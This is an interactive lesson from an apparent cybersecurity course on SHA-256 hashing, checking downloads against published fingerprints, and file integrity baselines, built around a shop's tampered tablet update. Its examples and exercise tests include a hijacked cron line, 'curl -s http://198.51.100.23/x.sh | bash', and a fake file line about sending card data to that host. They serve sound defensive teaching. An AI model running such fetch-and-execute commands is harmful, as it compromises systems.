---
title: "Fingerprints: Hashes and Integrity"
---
On Wednesday, the company that makes TundeMart's counter tablet app released version 2.4.1. Chidi downloaded it from the vendor's website at 10:00. A minute later he downloaded it again from a "faster mirror" link someone had posted in a developers' chat group. Both files are in your `downloads` folder, and Chidi has a question before he installs anything on the tablets that take customers' payments: "They have the same name and the same version number. Does it matter which one I use?"

It matters enormously, and by the end of this lesson you will be able to prove which file is genuine in one command. The tool is a **cryptographic hash**: a short **fingerprint** calculated from data. Hashes are the first building block of **cryptography**, the science of protecting information, and they answer the question every defender asks many times a day: "Is this exactly what it is supposed to be?" That property is called **integrity**, the I in the CIA triad from Module 1.

## A fingerprint for data

A hash function reads any amount of data, from one letter to a whole film, and produces a fixed-size fingerprint. **SHA-256**, the most widely used today, always produces 256 bits, written as 64 hexadecimal characters. A good hash has four properties:

- **Same input, same fingerprint**, on any computer, every time.
- **Any change, a completely different fingerprint**: one letter, one space or one invisible newline changes everything.
- **Fixed size**: a word and a 2 GB file both give 64 characters.
- **One-way**: you cannot work backwards from the fingerprint to the data.

```python run
import hashlib

for word in ["garri", "Garri", "garri "]:
    fingerprint = hashlib.sha256(word.encode()).hexdigest()
    print(f"{word!r:10} {fingerprint}")

big = "rice " * 100000
print("500,000 characters:", hashlib.sha256(big.encode()).hexdigest())
```

Hash functions work on **bytes**, the raw numbers computers store, so `.encode()` turns text into bytes first. `.hexdigest()` writes the fingerprint in hexadecimal. In the f-string, `!r` shows each word with its quotes, so you can see the trailing space in `'garri '`.

Look at the first two lines: one capital letter, and not a single character of the fingerprint stays in place. That is called the **avalanche effect**, and it is what makes hashes useful: a fingerprint cannot be "nearly right".

%% question q-hash-change | choice
Chidi changes one letter in a 2 GB video file. What happens to its SHA-256 fingerprint?
%% choice
One character of the fingerprint changes
%% choice
The fingerprint gets slightly longer
%% choice correct
The whole fingerprint changes, and it is still 64 characters long
%% choice
Nothing, because one letter is too small to notice in 2 GB
%% explain
Thanks to the avalanche effect, any change to the input, however small, gives a completely different fingerprint, and SHA-256 fingerprints are always 64 hexadecimal characters. This is why a single tampered byte in a download is caught.
%% end

## Checking a download

Vendors publish the fingerprint of each release, so anyone can check that their copy is exact. Chidi saved the vendor's fingerprint next to the download:

```shell sim label="Analyst workstation"
ls -l downloads
cat downloads/pos-update.bin.sha256
sha256sum downloads/pos-update.bin downloads/pos-update-mirror.bin
```

`sha256sum` prints the fingerprint of each file. The vendor's copy matches the published value; the mirror's does not. `sha256sum -c` does the comparison for you, reading a list of fingerprints and checking each file named in it:

```shell sim label="Analyst workstation"
cd downloads
sha256sum -c pos-update.bin.sha256
```

The same check in Python reads the file as bytes, with `"rb"` (read binary), so nothing is changed on the way in. Both downloads are attached to this lesson:

%% file pos-update.bin
TundeMart POS companion app
version 2.4.1, build 2026-03-01
signed release for the shop counter tablets
%% end

%% file pos-update-mirror.bin
TundeMart POS companion app
version 2.4.1, build 2026-03-01
signed release for the shop counter tablets
extra: send card data to 198.51.100.23
%% end

```python run
import hashlib

PUBLISHED = "ccbf9a23c36d269b5f6b70c8c82067e8e05e20b2c170dd7103b3f158e2ed3a10"

for name in ["pos-update.bin", "pos-update-mirror.bin"]:
    data = open(name, "rb").read()
    fingerprint = hashlib.sha256(data).hexdigest()
    verdict = "GENUINE" if fingerprint == PUBLISHED else "DO NOT INSTALL"
    print(f"{name:<22} {len(data):>4} bytes  {verdict}")
```

`:>4` lines the numbers up on the right. Now look inside the mirror's copy:

```shell sim label="Analyst workstation"
cat downloads/pos-update-mirror.bin
```

An extra line sends card data to `198.51.100.23`: the malware server from the threat bulletin in Module 5. Real tampered software hides its extra code far better than this, but the fingerprint catches it either way, without anyone needing to find the change. The same people who hijacked the shop's cron script were trying to get into the payment tablets too.

%% blueteam Check before you install
Compare the fingerprint of every download against the one the vendor publishes, before installing. Teams write the expected value into their install scripts, so a changed file stops the installation automatically.
%% end

## Every byte counts

A fingerprint covers **exactly** the bytes you give it, including ones you cannot see. The `echo` command adds a newline at the end of its text unless you say `-n`:

```shell sim label="Analyst workstation"
echo "garri" | sha256sum
echo -n "garri" | sha256sum
```

```python run
import hashlib

print(hashlib.sha256(b"garri").hexdigest())
print(hashlib.sha256(b"garri\n").hexdigest())
```

`b"garri"` writes bytes directly, and `\n` is the newline character. Two fingerprints, completely different, from what looks like the same word. Windows ends lines with two characters, `\r\n`, where Linux uses `\n` alone, so the same text saved on the two systems fingerprints differently:

```python run
import hashlib

linux = b"TundeMart POS companion app\n"
windows = b"TundeMart POS companion app\r\n"

print(len(linux), hashlib.sha256(linux).hexdigest()[:16])
print(len(windows), hashlib.sha256(windows).hexdigest()[:16])
print("Fixed:", hashlib.sha256(windows.replace(b"\r\n", b"\n")).hexdigest()[:16])
```

`[:16]` keeps the first 16 characters, enough to compare by eye. When a check fails on a file you believe is genuine, the first suspects are an extra newline, a space at the end, or Windows line endings.

%% question q-hash-newline | predict
What does this program print?

```python
import hashlib
a = hashlib.sha256(b"garri").hexdigest()
b = hashlib.sha256(b"garri\n").hexdigest()
print(a == b, len(a) == len(b))
```
%% answer
False True
%% explain
The newline is a real byte, so the fingerprints differ completely. Both are still SHA-256 fingerprints, so both are 64 characters long.
%% end

## Watching files for changes

Fingerprints are also how defenders notice a file that **should not** change. Take a fingerprint of each important file once, as a **baseline**, and compare later. Here is the idea applied to the shop server's cron script, before and after Thursday morning:

```python run
import hashlib

def fingerprint(text):
    return hashlib.sha256(text.encode()).hexdigest()

monday = {
    "/tmp/.cache/update.sh": "#!/bin/bash\n# cache cleaner for the shop (Chidi, Nov 2025)\nfind /var/www/html/cache -mmin +60 -delete\n",
    "/usr/local/bin/backup.sh": "#!/bin/bash\nmysqldump --all-databases > /var/backups/shop.sql\n",
}
thursday = dict(monday)
thursday["/tmp/.cache/update.sh"] = "#!/bin/bash\n# cache cleaner for the shop (Chidi, Nov 2025)\n# find /var/www/html/cache -mmin +60 -delete\ncurl -s http://198.51.100.23/x.sh | bash\n"

baseline = {path: fingerprint(text) for path, text in monday.items()}
for path, text in thursday.items():
    status = "unchanged" if fingerprint(text) == baseline[path] else "CHANGED"
    print(f"{status:<10} {path}")
```

`dict(monday)` makes a copy, so changing Thursday's version leaves Monday's alone. `{path: fingerprint(text) for ...}` builds a dictionary in one line, the way square brackets build a list. A baseline check like this, run every few minutes, would have raised the alarm at 09:09, seconds after the script was edited. Tools that do this professionally are called **file integrity monitors**.

Fingerprints work as indicators too. The bulletin in Module 5 listed the SHA-256 of `x.sh`. Fingerprint every file on a server, and you can find that program even if the attackers renamed it.

## What a fingerprint cannot prove

A fingerprint proves that two pieces of data are identical. It cannot prove **who** made them. If the mirror site had published its own `.sha256` file, its fingerprint would have matched its own tampered download perfectly. So:

- Take the fingerprint from a source the attacker cannot change, like the vendor's own website over HTTPS, not from the place you got the file.
- For stronger proof, vendors **sign** their releases, and secrets shared between two systems use **keyed** fingerprints. Those are the next two lessons.

Old hash functions are no longer safe for security. Researchers can create two different files with the same **MD5** or **SHA-1** fingerprint (a **collision**), which lets an attacker swap one for the other unnoticed. You can often tell the function by the length of the fingerprint:

```python run
import hashlib

for name in ["md5", "sha1", "sha256", "sha512"]:
    fingerprint = hashlib.new(name, b"garri").hexdigest()
    print(f"{name:<7} {len(fingerprint):>3} hex characters")
```

`hashlib.new(name, data)` picks the hash function by name. MD5 and SHA-1 are fine for spotting accidental damage, never for security.

%% redteam Swap both, or downgrade
Attackers who can change a download usually try to change the published fingerprint too, or point victims at a page using MD5, where they can craft a collision. A fingerprint is only as trustworthy as the place you read it from.
%% end

## Your turn

%% exercise ex-hash-text | Fingerprint a word
Print the SHA-256 fingerprint of the text `TundeMart`, in hexadecimal.

```output
a4acb5a5bf648594c6f0555c048d7af2c64fb0f91bc8a2cd00fff5115da4089a
```
%% starter
import hashlib

# Print the SHA-256 fingerprint of "TundeMart"
%% solution
import hashlib

print(hashlib.sha256("TundeMart".encode()).hexdigest())
%% tests
expect_output("a4acb5a5bf648594c6f0555c048d7af2c64fb0f91bc8a2cd00fff5115da4089a")
check(calls("sha256"), "calculates the fingerprint with hashlib.sha256()")
%% hint
`hashlib.sha256()` needs bytes: `"TundeMart".encode()`.
%% hint
Call `.hexdigest()` on the result and print it.
%% end

%% exercise ex-hash-verify | Verify a download
Write a function `verify(data, published)` that takes a file's contents as bytes and a published SHA-256 fingerprint, and returns `True` if they match. Published values are often copied with capital letters or a stray space or newline, so ignore those.
%% starter
import hashlib

def verify(data, published):
    # Compare the file's fingerprint with the published one
    pass
%% solution
import hashlib

def verify(data, published):
    return hashlib.sha256(data).hexdigest() == published.strip().lower()
%% tests
good = open("pos-update.bin", "rb").read()
bad = open("pos-update-mirror.bin", "rb").read()
PUBLISHED = "ccbf9a23c36d269b5f6b70c8c82067e8e05e20b2c170dd7103b3f158e2ed3a10"
expect(verify(good, PUBLISHED), True, "the vendor's copy")
expect(verify(bad, PUBLISHED), False, "the mirror's copy")
expect(verify(good, " " + PUBLISHED.upper() + "\n"), True, "capitals and stray spaces")
expect(verify(b"", "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"), True, "an empty file")
%% hint
`hashlib.sha256(data).hexdigest()` is the file's fingerprint; `data` is already bytes, so no `.encode()` is needed.
%% hint
Clean the published value with `.strip().lower()` before comparing with `==`.
%% end

%% exercise ex-hash-compare | Challenge: the integrity monitor
Write a function `compare(baseline, files)` that takes a baseline (a dictionary from file name to SHA-256 fingerprint) and the files as they are now (a dictionary from file name to contents as bytes). Return a list of strings, one for each file that is not unchanged, ordered by file name:

- `"CHANGED name"` if its fingerprint differs from the baseline
- `"NEW name"` if it is not in the baseline
- `"MISSING name"` if it is in the baseline but no longer present
%% starter
import hashlib

def compare(baseline, files):
    # Look at every file name from both dictionaries, in order
    pass
%% solution
import hashlib

def compare(baseline, files):
    report = []
    for name in sorted(set(baseline) | set(files)):
        if name not in files:
            report.append("MISSING " + name)
        elif name not in baseline:
            report.append("NEW " + name)
        elif hashlib.sha256(files[name]).hexdigest() != baseline[name]:
            report.append("CHANGED " + name)
    return report
%% tests
import hashlib
fp = lambda data: hashlib.sha256(data).hexdigest()
base = {"backup.sh": fp(b"mysqldump"), "update.sh": fp(b"find cache -delete"), "notes.txt": fp(b"hello")}
now = {"backup.sh": b"mysqldump", "update.sh": b"curl -s http://198.51.100.23/x.sh | bash", "x.sh": b"???"}
expect(compare(base, now), ["MISSING notes.txt", "CHANGED update.sh", "NEW x.sh"], "a busy morning")
expect(compare(base, {"backup.sh": b"mysqldump", "update.sh": b"find cache -delete", "notes.txt": b"hello"}), [], "nothing changed")
expect(compare({}, {"a.txt": b"1"}), ["NEW a.txt"], "an empty baseline")
%% hint
`set(baseline) | set(files)` is every file name from both dictionaries; `sorted()` puts them in order.
%% hint
For each name, check `not in files` first (missing), then `not in baseline` (new), and only then compare fingerprints.
%% hint
The current fingerprint is `hashlib.sha256(files[name]).hexdigest()`.
%% end

## What you learned

- A **cryptographic hash** turns any data into a fixed-size **fingerprint**: same input, same fingerprint; any change, a completely different one (the **avalanche effect**); and no way back.
- `hashlib.sha256(data).hexdigest()` gives a 64-character SHA-256 fingerprint; text must be encoded to bytes first, and files read with `"rb"`.
- `sha256sum` and `sha256sum -c` check downloads against published fingerprints: the mirror's tablet app was tampered with, and pointed at the bulletin's malware server.
- Every byte counts, including newlines from `echo` and Windows line endings.
- A **baseline** of fingerprints catches files that change; fingerprints also work as indicators to find renamed malware.
- A fingerprint proves sameness, not authorship: read it from a trusted place, and never rely on MD5 or SHA-1 for security.
